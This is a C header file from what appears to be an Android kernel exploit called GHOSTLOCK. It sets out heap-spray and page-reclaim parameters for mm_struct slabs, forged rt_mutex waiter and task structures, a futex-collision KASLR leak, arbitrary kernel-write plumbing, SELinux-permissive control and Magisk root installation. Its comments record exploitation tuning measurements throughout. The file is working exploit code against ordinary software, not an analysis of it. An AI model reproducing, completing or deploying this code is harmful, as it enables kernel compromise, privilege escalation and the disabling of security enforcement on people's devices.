#ifndef COMMON_H
#define COMMON_H

#define _GNU_SOURCE
#define __ARM 1

#include "offset.h"

#define PAGE_SHIFT 12
#define PAGE_SIZE (1UL << PAGE_SHIFT)
#define KS_PAGE_SIZE 4096
#define KS_PAGE_MASK 0xfffULL

#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/memfd.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <termios.h>
#include <ucontext.h>
#include <time.h>

/* ---- THE ONLY CONFIG (config.h) ------------------------------------------
 * Every GHOSTLOCK_* read in this tree now resolves against ONE static table
 * instead of the process environment.  Three classes of key:
 *
 *   1. in gl_cfg_table  -> the value in config.h wins.  These are the tuning
 *      knobs; they no longer have a runtime setter, on purpose.  A knob that
 *      can be flipped between two runs is how this project convinced itself
 *      that a silently-inverted config was a "lottery".
 *   2. in gl_env_passthrough -> genuine per-install/per-boot FACTS (paths, the
 *      BFU/AFU label, the assembled Magisk shim).  These must stay dynamic.
 *   3. anything else       -> NULL, exactly as before for the dead knobs nobody
 *      ever set.  The difference is that the set is now visible in one place.
 *
 * Non-GHOSTLOCK_ names (PATH, TMPDIR, ...) are untouched.
 * -------------------------------------------------------------------------- */
#include "config.h"

static const char *const gl_env_passthrough[] = {
  /* the one real device fact that is not a tuning choice */
  "GHOSTLOCK_CE",
  /* ---- app-injected POLICY key (the app owns it at run time) --------------
   * The in-app switch "越狱后恢复 SELinux 强制模式" writes KEEP_PERMISSIVE, and
   * the payload must SEE it.  It was removed from gl_cfg_table precisely so the
   * switch could win -- and that silently re-killed the switch, because this
   * shim answers NULL for anything neither in the table nor here.
   * Measured 2026-10-14 00:12 (shot probe1): enforce stayed 0 at the end and the
   * C-side keep_permissive_wanted() never saw the app's "0".
   * NOTE the asymmetry that hid this: the root script reads $GHOSTLOCK_* from the
   * exec'd shell's ENVIRONMENT (which the app does set), so the shell half worked
   * while the C half returned NULL. */
  "GHOSTLOCK_KEEP_PERMISSIVE",
  /* per-install paths, injected by the app every run */
  "GHOSTLOCK_HOME", "GHOSTLOCK_STATUS_FILE", "GHOSTLOCK_PAYLOAD_LOG",
  "GHOSTLOCK_PAYLOAD_LOG_SELF", "GHOSTLOCK_PUBLISH_DIR", "GHOSTLOCK_RECIPE",
  "GHOSTLOCK_ROOT_SOCK", "GHOSTLOCK_KSU_LOG", "GHOSTLOCK_UITRIM",
  /* assembled per-install by the session-Magisk shim */
  "GHOSTLOCK_MAGISK_APK", "GHOSTLOCK_MAGISK_BUNDLE",
  "GHOSTLOCK_MAGISK_ASSEMBLER", "GHOSTLOCK_MAGISK_SHIM_LOG",
  "GHOSTLOCK_MAGISK_SU_UID", "GHOSTLOCK_MAGISK_ENABLE",
};

static inline const char *gl_getenv_real(const char *k) { return getenv(k); }

static inline const char *gl_env(const char *k) {
  if (!k) return (const char *)0;
  if (strncmp(k, "GHOSTLOCK_", 10) != 0) return gl_getenv_real(k); /* not ours */
  /* ---- EXPERIMENT ESCAPE HATCH -------------------------------------------
   * Without this, the table is the single source of truth and an env override
   * is SILENTLY ignored -- which is how a run intended to measure something
   * (GHOSTLOCK_MCAST_PROBE=1) produced probe=0 and looked like a normal run.
   * Read with the REAL getenv so the switch itself cannot recurse.
   * Default stays strict: you must ask for it explicitly. */
  {
    const char *allow = gl_getenv_real("GHOSTLOCK_ALLOW_ENV");
    if (allow && allow[0] == '1' && allow[1] == '\0') {
      /* Explicit env WINS, but an UNSET key must still fall back to the table.
       *
       * This used to be a bare `return gl_getenv_real(k)`, which sounds right
       * and is not: it made every key the env did NOT mention answer NULL, i.e.
       * it silently dropped config.h's value for that key.  Measured 2026-10-14
       * 14:06 (shot rr1, GHOSTLOCK_ALLOW_ENV=1;GHOSTLOCK_MCAST_RESTAMP=4000000,
       * nothing else set): the log printed "W1: SELinux attempt 1/5" although
       * the known-good configuration is 1/1 -- because MAX_ATTEMPTS is baked as
       * "1" and the env did not set it, so the cap vanished and the caller's 5
       * stood.  Every experiment since 00:17 that used the escape hatch ran
       * with that confound (w3a..w3e, p1..p3, rr1, rr2).
       *
       * With this order the hatch means "override what you set", not "discard
       * everything I did not set", which is what makes a single-variable shot
       * single-variable. */
      const char *v = gl_getenv_real(k);
      if (v) return v;
      return gl_cfg(k);
    }
  }
  for (unsigned i = 0; i < sizeof(gl_env_passthrough) / sizeof(*gl_env_passthrough); i++)
    if (strcmp(k, gl_env_passthrough[i]) == 0) return gl_getenv_real(k);
  return gl_cfg(k);   /* table, or NULL for a knob nobody owns */
}
#define getenv(k) gl_env(k)
#include <unistd.h>

#include "kernelsnitch/utils.h"

#define KERNEL_PAGE_SETUP_ATTEMPTS 6
#define SKB_DATA_DELTA (-0xe80LL)
#define MM_STRUCT_SZ 0x500

/* mm_struct stride; 0 uses MM_STRUCT_SZ above. */
#define mm_struct_sz()                                                        \
  (active_offsets && active_offsets->mm_struct_sz                             \
       ? active_offsets->mm_struct_sz                                         \
       : MM_STRUCT_SZ)

/* Number of one-object-per-slab spray slabs.  These are the slabs that end up
 * non-empty and frozen on the per-CPU partial list; a drain moves them to the
 * node partial list, and only n->nr_partial >= min_partial (5 for mm_struct)
 * lets an emptied slab take the discard_slab() path instead of being frozen
 * again.  5 is not enough margin: the drain fires on the 8th add, so only the
 * slabs added before that point move at once. */
#define MM_PARTIALS 16
extern int g_core_main;
extern int g_core_consumer;
/* Reclaim diagnostics: sample /proc/slabinfo and log every reclaim send.
 * GHOSTLOCK_DIAG=1, or implicit in --spray-only. Pure observation, no
 * kernel writes, so it is safe to enable around a live spray. */
extern int g_diag;
/* Sampled mm_struct slab counters + node nr_slab_unreclaimable; see util.c. */
void diag_snap(const char *tag);
/* Wait for the machine to go quiet before touching anything: GHOSTLOCK_SETTLE=1.
 * See the comment on settle_gate() in util.c -- the AFU failure mode is churn
 * taking the reclaimed page inside the free->reclaim window. */
void settle_gate(void);
#define CORE (g_core_main)
#define CONSUMER_CORE (g_core_consumer)
/* 8, matching the reference execution block upstream ships for a validated
 * 5.15 device (app/src/main/assets/kernel_profiles/
 * 5.15.119-android13-8-g6ff5097ee32a-ab1764665171.conf -> kernelsnitch.collisions
 * = 8).  Collisions are the leak's SIGNATURE STRENGTH: total_futexes scales with
 * it, and each extra colliding bucket makes it far less likely that some other
 * mm_struct reproduces the pattern -- which is exactly the failure we kept
 * seeing ("perf task: <kernel-image address>", three rounds in a row, leak
 * unusable).  Ours was 4. */
#define KSNITCH_COLLISIONS 8

/* Reclaim geometry.
 *
 * The page we reclaim is one fully-freed mm_struct slab, so the skb frag page
 * must be *the same order as that slab*: only then does discard_slab() hand a
 * complete block straight back to the buddy hole that the next frag
 * allocation pops, at an address we know. Anything else needs buddy
 * coalescing with a neighbour that CONFIG_SHUFFLE_PAGE_ALLOCATOR does not
 * promise is free.
 *
 * The two orders are independent knobs and used to be conflated into one
 * MM_ORDER=3 (the unix stream frag order, which is what the 32 KB default
 * below comes from):
 *   - frag order: unix_stream_sendmsg() passes max_page_order=3 to
 *     sock_alloc_send_pskb(), and alloc_skb_with_frags() picks
 *     order = max(o : 2^o <= npages(data_len)), so it is *selectable* by the
 *     send length (see SKB_SEND_SIZE below).
 *   - slab order: SLUB calculate_order() for mm_struct (objsize 0x400) =
 *     max(slub_min_order, get_order(min_objects * 0x400)) with
 *     min_objects = 4 * (fls(nr_cpus) + 1): 16 objects / 16 KB / order 2 on a
 *     4-CPU SoC, but 20 objects / 32 KB / order 3 on an 8-CPU one. So it is
 *     per-device and must not be assumed.
 * mm_slab_order() below resolves it; MM_SLAB_ORDER_DEFAULT is only the last
 * resort. */
#define MM_SLAB_ORDER_DEFAULT 2
#define MM_SLAB_ORDER_MAX 6
extern unsigned g_mm_slab_order;
#define mm_slab_order() (g_mm_slab_order ? g_mm_slab_order : MM_SLAB_ORDER_DEFAULT)
#define MM_SLAB_ORDER mm_slab_order()

#define ORDER_SIZE (PAGE_SIZE << MM_SLAB_ORDER)

/* unix_stream_sendmsg(): data_len = round_up(min(len,0x8e80) - 0xe80, PAGE),
 * so the first 0xe80 bytes of every send land in the skb's linear head and
 * the frag page starts at buffer offset 0xe80. Sending SKB_SEND_SIZE bytes
 * therefore yields npages(SKB_FRAG_SIZE) and exactly one frag page. */
#define SKB_LINEAR_PREFIX 0xe80
#define SKB_FRAG_SIZE ORDER_SIZE
#define SKB_FRAG_COUNT 1
#define SKB_SEND_SIZE (SKB_LINEAR_PREFIX + SKB_FRAG_SIZE * SKB_FRAG_COUNT)
#define SKB_RECLAIM_SENDS 64
/* One socketpair queues ~26 skbs at SO_SNDBUF=1MB (wmem_max clamps it to
 * 512 KiB and each 0x4e80 skb charges ~0x5280 of truesize).  More pairs is the
 * only way to widen the reclaim, because each pair's own send queue caps it. */
/* 16 -> 64 (2026-09-30).  The binding constraint at AFU is breadth, not the
 * head of the list: presteal_pool(0) releases ~1040 order-2 blocks one
 * instruction before close(memfd_leak), so the target block is one entry among
 * a thousand and the reclaim used to queue only 416 frags -- it could never
 * exhaust the pool and reach a target that was not already the very next one
 * popped.  Each pair still queues ~26 skbs (its send queue caps it), so 64
 * pairs is ~1664 frag pages == ~26 MB held; select with GHOSTLOCK_PAIRS. */
#define SKB_RECLAIM_PAIRS 64
/* Pairs used for the two order-2 pool manoeuvres (see presteal_pool()):
 * held during the mm_struct spray to drain the UNMOVABLE order-2 pool, then
 * released in one burst just before close(memfd_leak) to push the per-CPU
 * page count past `high` so that free is committed to the buddy. 40 pairs is
 * ~1000 order-2 blocks == ~4000 pages, comfortably over any sane pcp->high. */
#define SKB_PRESTEAL_PAIRS 40
/* Upper bound for GHOSTLOCK_PRESTEAL_PAIRS.  40 pairs is ~1040 order-2 blocks
 * == ~16 MB held, which is enough to drain the order-2 MIGRATE_UNMOVABLE list
 * on a quiet machine (measured at BFU 2026-10-01: free_area[Unmovable][2] held
 * 1284 pages == ~321 blocks).  It is NOT enough to touch the higher orders, and
 * that is exactly what an experiment needs to control: /proc/pagetypeinfo at
 * BFU also showed Unmovable free pages at orders 3..10 (594/574/216/54/11/4/5/7),
 * and it is those big blocks that let __rmqueue_fallback() relabel a whole
 * pageblock.  Holding them instead forces every slab allocation down to the
 * order-2 fallback path, which is the AFU-like condition we want to reproduce
 * on a machine we can still read /proc/kpageflags on.  Each pair costs two fds
 * and queues ~26 skbs, so 256 pairs is ~6656 blocks == ~104 MB of frag pages --
 * past any sane fd limit, hence the cap. */
#define SKB_PRESTEAL_PAIRS_MAX 256
#define FOPS_TABLE_OFF FOPS_OFF
#define SKB_FRAG_BIAS 0

#define FAKE_TASK_PRIO 120
#define FAKE_WAITER_PRIO 140
#define FAKE_TASK_UCLAMP_REQ_OFF 0x350
#define FAKE_TASK_UCLAMP_OFF 0x358
#define FAKE_UCLAMP_ACTIVE_BIT 16
#define FAKE_UCLAMP_MIN_ACTIVE (1U << FAKE_UCLAMP_ACTIVE_BIT)
#define FAKE_UCLAMP_MAX_ACTIVE \
  (1024U | (19U << 11) | (1U << FAKE_UCLAMP_ACTIVE_BIT))

#define TASK_COMM_LEN 16

#define P0_KERNEL_PHYS_DELTA (p0_kernel_phys_load - P0_PHYS_OFFSET)
#define P0_DATA_ALIAS_CONST(image_addr) \
  (P0_PAGE_OFFSET | ((image_addr) - KIMAGE_TEXT_BASE + P0_KERNEL_PHYS_DELTA))

#define CONSUMER_MAX_CALLS 1
#define PSELECT_ROUTE_NFDS 320
#define PSELECT_CONSUMER_NICE 19
#define PSELECT_CONSUMER_BURST_CALLS 1
#define PSELECT_CONSUMER_SETTLE_USEC 250000
#define PSELECT_ENTER_DELAY_USEC 50000
/* select() timeout defaults; the compact route overrides both. */
#ifndef PSELECT_TIMEOUT_SEC
#define PSELECT_TIMEOUT_SEC 0
#endif
#ifndef PSELECT_TIMEOUT_USEC
#define PSELECT_TIMEOUT_USEC 200000
#endif
#ifndef ROUTE_WAIT_SECONDS
#define ROUTE_WAIT_SECONDS 1
#endif
#define SLIDE_NFULNL_LOGGER \
  data_addr(SLIDE_NFULNL_LOGGER_IMAGE)
#define SLIDE_LOGGERS_0_1 data_addr(SLIDE_LOGGERS_0_1_IMAGE)
#define SLIDE_RANDOM_BOOT_ID_DATA \
  data_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE)
#define SLIDE_INIT_TASK data_addr(SLIDE_INIT_TASK_IMAGE)
#define SLIDE_ROOT_TASK_GROUP \
  data_addr(SLIDE_ROOT_TASK_GROUP_IMAGE)
#define SLIDE_SYSCTL_BOOTID data_addr(SLIDE_SYSCTL_BOOTID_IMAGE)

struct kernelsnitch_shared_state;

struct local_sched_attr {
  uint32_t size;
  uint32_t sched_policy;
  uint64_t sched_flags;
  int32_t sched_nice;
  uint32_t sched_priority;
  uint64_t sched_runtime;
  uint64_t sched_deadline;
  uint64_t sched_period;
};

struct mm_ctx {
  size_t mm_cnt;
  pid_t *childs;
  int *memfds;
};

extern uintptr_t page_base;
extern uintptr_t last_mm_struct;
extern uintptr_t fake_lock;
extern uintptr_t fake_lock2;
extern uintptr_t fake_w02;
extern uintptr_t fake_task2;
void select_route_slot(int slot);
extern int g_route_slot;
extern uintptr_t g_route_owner[2];
extern uintptr_t g_owner_pool[8];
extern int g_owner_count;
extern int g_walk_seq;
void set_route_owners(uintptr_t slot0_owner, uintptr_t slot1_owner);
extern uintptr_t fake_w0;
extern uintptr_t fake_task;
/* LOCK_MM completeness: real task_structs to give the mcast stamp's
 * `waiter->task` (fops.c writes `waiter+0x30 = fake_task`) so the PI walk's
 * try_to_wake_up() never touches the payload page.  Filled by
 * prepare_skb_payload() with the same owner-pool pair the page template uses. */
extern uintptr_t g_lock_mm_task[2];
extern uintptr_t fake_parent;
extern uintptr_t fake_right;
/* Set by main.c to override the write value from outside util.c (used by the
 * role-swapped W2 where the ADDRESS goes in fake_right and the DATA in
 * pselect_custom_target -- see rb_erase arm A in the 5.15 disassembly). */
extern uintptr_t g_fake_right_override;
extern uintptr_t fake_dst;  /* forged node->rb_left: where the write lands */
extern uintptr_t fake_left;
extern uintptr_t fake_fops;
extern int pselect_custom_write;
extern uintptr_t pselect_custom_target;

extern uint32_t f_wait;
extern uint32_t f_pi_target;
extern uint32_t f_pi_chain;
extern atomic_int waiter_ready;
extern atomic_int waiter_waiting;
extern atomic_int owner_started;
extern atomic_int owner_chain_done;
extern atomic_int route_done;
extern atomic_int waiter_tid;
extern atomic_int punch_consume_go;
extern atomic_int punch_consume_stop;
extern atomic_int consumer_calls;
extern atomic_int consumer_success;
extern atomic_int consumer_inflight;
extern atomic_int consumer_release_ack;
extern atomic_int consumer_done_seq;
extern atomic_int main_route_delay_usec;
/* Out-of-band result of the multicast stamp setsockopt() -- see main.c. */
extern atomic_int route_stamp_ret;
/* Duty-cycle probe counters (fops.c, restamp loop).  main.c reports them on
 * `consumer FIRE` so the measurement survives the walk that may crash. */
extern unsigned long long gl_duty_sc_ns, gl_duty_sp_ns;
extern long gl_duty_sc_n;
extern atomic_int route_stamp_errno;
extern int route_last_step;
extern int route_last_errno;
extern int memfd_leak;
/* real task_struct pointer for the task running this process (perf-sampled,
 * like child_main's leak).  The forged rt_mutex_waiter's own task field is
 * fully under our control and is completely independent of rb_left (the write
 * destination), so remove_waiter()'s wake_up_state()+put_task_struct() pair
 * can be pointed at a task that is actually scheduled instead of at the
 * never-scheduled static init_task.  0 means "leak failed", and util.c falls
 * back to init_task. */
extern uintptr_t g_leaked_current;
uintptr_t perf_find_task(void);

int run_exploit(int argc, char **argv);
void read_first_line(const char *path, char *buf, size_t len);
void log_startup_context(void);
void init_cpu_config(void);
void disable_rseq_for_thread(void);
void init_p0_profile(void);
unsigned resolve_mm_slab_order(void);
extern uint64_t p0_kernel_phys_load;
/* Direct map end, from a rooted run's iomem dump or the target.h default. */
extern uint64_t g_direct_map_end;
extern uintptr_t g_init_cred_image;
struct kernel_offsets;
extern const struct kernel_offsets *active_offsets;
long futex_op(
    uint32_t *uaddr, int op, uint32_t val,
    const struct timespec *timeout, uint32_t *uaddr2, uint32_t val3);
long sched_setattr_tid(int tid, int nice_value);
uintptr_t p0_data_alias(uintptr_t image_addr);
uintptr_t data_addr(uintptr_t image_addr);
void clear_pselect_write(void);
void put64(unsigned char *p, size_t off, uint64_t value);
void put32(unsigned char *p, size_t off, uint32_t value);
pid_t clone_child(void);
pid_t clone_leak_child(void);
int open_memfd(pid_t child);
void kill_child(pid_t child);
void close_reclaim_sockets(void);
void setup_kernelsnitch(void);
int kernelsnitch_collisions_ready(void);
void run_kernelsnitch_bruteforce(void);
uintptr_t current_kernelsnitch_mm_struct(void);
uintptr_t cleanup_kernelsnitch(void);
void close_ctx_memfds(struct mm_ctx *ctx);
void free_ctx_storage(struct mm_ctx *ctx);
void cleanup_page_prepare_state(void);
int clone_memfd(void);
void prepare_ctxs(void);
int prepare_skb_payload(uintptr_t base);
uintptr_t prepare_kernel_page(void);
uintptr_t prepare_good_kernel_page(void);

void log_sync(void);
/* Crash-survivable logging (util.c): writes the line to stdout AND directly to
 * $GHOSTLOCK_PAYLOAD_LOG, because the app mirrors stdout through a PIPE and a
 * kernel panic destroys whatever the bridge has not read yet. */
extern int g_log_fd;
void gl_crit(const char *fmt, ...);
void gl_log_open_from_env(void);
void fdset_put_word(fd_set *set, int word, uint64_t value);
uint64_t fdset_get_word(const fd_set *set, int word);
int tcp_route_selected(void);
/* Multicast-waiter route: the 5.x W1/W2 carrier
 * (setsockopt MCAST_BLOCK_SOURCE -> ip_setsockopt()'s group_source_req local).
 * Selected by GHOSTLOCK_ROUTE=multicast (or GHOSTLOCK_MCAST=1); otherwise the
 * legacy tcp/pselect selection stays in charge. */
int multicast_route_selected(void);
unsigned multicast_waiter_off(void);
void open_selected_fds(
    fd_set *in, fd_set *out, fd_set *ex, int read_fd, int write_fd);
void reserve_standard_io(void);
void prepare_pselect_fdsets(fd_set *in, fd_set *out, fd_set *ex);
void do_pselect_fake_lock_route(void);
void do_tcp_fake_lock_route(void);
void do_multicast_fake_lock_route(void);
void reset_main_route_state(void);
int run_main_route_threads(void);
void set_pselect_write_mode(uintptr_t target, int mode);

#include "runtime_struct_offsets.h"

#endif
